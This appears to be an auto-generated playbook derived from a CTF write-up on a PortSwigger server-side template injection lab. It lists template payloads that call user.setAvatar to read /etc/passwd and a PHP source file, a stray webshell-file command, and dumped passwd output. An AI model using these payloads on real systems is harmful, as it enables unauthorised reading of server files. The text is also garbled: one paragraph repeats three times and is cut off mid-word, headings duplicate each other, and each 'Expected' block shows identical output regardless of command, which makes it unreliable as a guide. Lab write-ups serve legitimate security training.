# Server-side template injection with a custom exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16D597434AE7F746`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Server-Side-Template-Injection/SSTI-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Template-Injection/SSTI-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Server-side template injection with a custom exploit! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Server-side template injection with a custom exploit! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for Server-side template injection with a custom exploit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, curl, file

## Phases

### exploitation: Exploitation

Login as user wiener: As you can see, in my account page, we can change our preferred name. In previous lab, we found that this function is vulnerable to Server-Side Template Injection(SSTI). To exploit this, we can intercept Submit request via Burp Suite: Then, go to one of those posts in the home page: And leave a comment: Now, let's try to trigger a SSTI vulnerability via changing the blog-post-author-display parameter value: As you can see, our username changed to a SSTI payload, and 7 * 7 i

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Template-Injection]
└─# echo '' > webshell.jpg.php

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Template-Injection]
└─# cat /home/nam/Downloads/avatar 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
[...]

### exploitation: Exploitation (command 2)

Login as user wiener: As you can see, in my account page, we can change our preferred name. In previous lab, we found that this function is vulnerable to Server-Side Template Injection(SSTI). To exploit this, we can intercept Submit request via Burp Suite: Then, go to one of those posts in the home page: And leave a comment: Now, let's try to trigger a SSTI vulnerability via changing the blog-post-author-display parameter value: As you can see, our username changed to a SSTI payload, and 7 * 7 i

```php
user.setAvatar('/etc/passwd','image/png')
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Template-Injection]
└─# cat /home/nam/Downloads/avatar 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
[...]

### exploitation: Exploitation (command 3)

Login as user wiener: As you can see, in my account page, we can change our preferred name. In previous lab, we found that this function is vulnerable to Server-Side Template Injection(SSTI). To exploit this, we can intercept Submit request via Burp Suite: Then, go to one of those posts in the home page: And leave a comment: Now, let's try to trigger a SSTI vulnerability via changing the blog-post-author-display parameter value: As you can see, our username changed to a SSTI payload, and 7 * 7 i

```php
user.setAvatar('/home/carlos/User.php','image/png')
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Template-Injection]
└─# cat /home/nam/Downloads/avatar 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Server-Side-Template-Injection/SSTI-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Template-Injection/SSTI-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
